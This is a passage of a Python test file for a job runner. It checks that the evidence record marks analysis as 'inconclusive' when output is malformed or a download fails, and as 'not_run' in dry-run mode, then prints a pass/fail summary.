    assert real(c) == 0
    e = ev()
    assert e["analysis"]["verdict"] == "inconclusive" and e["counts"] is None
    assert json.loads((run_real.OUT / "raw_output.json").read_text()) == {"weird": "format"}
    c = OutputClient([plan(5)], output_exc=ValueError("not json"))
    assert real(c) == 0
    e = ev()
    assert e["analysis"]["verdict"] == "inconclusive" and "download failed" in e["analysis"]["reason"]
    assert e["job_id"] == "job-1" and not any(x.startswith("cancel") for x in c.calls), c.calls


@case("dry runs: evidence states the hypothesis and analysis=not_run")
def _():
    c = MockClient([plan(5)])
    assert execute(c, OQ_SINGLE_RUN_CAP_CREDITS=None, OQ_DRY_RUN="1") == 0
    e = ev()
    assert e["hypothesis"]["claim"].startswith("H1") and e["analysis"]["verdict"] == "not_run"
    c = MockClient([plan(5)])
    assert execute(c, OQ_DRY_RUN="1") == 0
    assert ev()["analysis"]["verdict"] == "not_run"


if __name__ == "__main__":
    for n, ok, msg in results:
        print(("PASS" if ok else "FAIL"), "-", n, ("" if ok else f"\n      {msg}"))
    bad = [r for r in results if not r[1]]
    print(f"\n{len(results)-len(bad)}/{len(results)} cases passed")
    sys.exit(1 if bad else 0)
